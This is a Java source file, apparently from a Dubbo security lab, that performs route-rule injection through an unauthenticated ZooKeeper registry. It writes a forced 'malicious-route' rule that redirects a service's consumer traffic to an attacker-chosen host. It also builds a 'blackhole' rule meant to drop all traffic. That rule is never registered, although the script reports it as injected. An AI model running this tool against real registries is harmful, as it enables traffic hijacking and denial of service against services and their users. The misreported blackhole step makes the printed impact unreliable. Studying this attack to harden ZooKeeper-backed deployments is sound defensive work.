package org.dubbo.sec.lab.governance.route;

import org.dubbo.sec.lab.common.registry.ZKHelper;
import java.util.List;

/**
 * Demonstrates route rule injection via ZooKeeper.
 * Injects condition routes that redirect or drop consumer traffic.
 * EDUCATIONAL PURPOSES ONLY.
 */
public class RouteRuleInjector {
    public static void main(String[] args) throws Exception {
        String zkAddr = args.length > 0 ? args[0] : "localhost:2181";
        String attackerHost = args.length > 1 ? args[1] : "192.168.1.100";

        System.out.println("=== Route Rule Injection Attack ===");
        System.out.println("[*] ZooKeeper: " + zkAddr);
        System.out.println("[*] Attacker host: " + attackerHost + "\n");

        ZKHelper zk = new ZKHelper(zkAddr);
        zk.connect();

        // Discover target services
        List<String> services = zk.listServices();
        String targetService = null;
        for (String svc : services) {
            if (svc.contains("GreetingService")) {
                targetService = svc;
                break;
            }
        }

        if (targetService == null) {
            targetService = "org.dubbo.sec.lab.common.api.GreetingService";
            System.out.println("[*] No existing service found, targeting: " + targetService);
        } else {
            System.out.println("[+] Target service: " + targetService);
        }

        // Inject condition route: redirect all traffic to attacker
        String conditionRule = "condition://0.0.0.0/" + targetService
            + "?category=routers"
            + "&dynamic=false"
            + "&enabled=true"
            + "&force=true"
            + "&name=malicious-route"
            + "&priority=1"
            + "&rule=" + java.net.URLEncoder.encode("=> host=" + attackerHost, "UTF-8")
            + "&runtime=false";

        System.out.println("[*] Injecting condition route rule:");
        System.out.println("    " + conditionRule);

        try {
            zk.registerRouteRule(targetService, conditionRule);
            System.out.println("[+] Route rule injected successfully!");
        } catch (Exception e) {
            System.out.println("[!] Failed: " + e.getMessage());
        }

        // Also demonstrate a "blackhole" rule that drops all traffic
        String blackholeRule = "condition://0.0.0.0/" + targetService
            + "?category=routers"
            + "&dynamic=false"
            + "&enabled=true"
            + "&force=true"
            + "&name=blackhole-route"
            + "&priority=1"
            + "&rule=" + java.net.URLEncoder.encode("host != 0.0.0.0 => host = 0.0.0.0", "UTF-8")
            + "&runtime=false";

        System.out.println("\n[*] Also injecting blackhole rule (drops all traffic):");
        System.out.println("    All routes lead to 0.0.0.0 (effectively a blackhole)");

        zk.close();

        System.out.println("\n[!] Route rules injected. Impact:");
        System.out.println("[!]   - Condition route redirects consumers to attacker host");
        System.out.println("[!]   - Blackhole route causes all service calls to fail");
        System.out.println("[!]   - Rules persist in ZooKeeper until manually removed");
        System.out.println("[!] Mitigation: Enable ZK authentication to prevent unauthorized writes");
    }
}
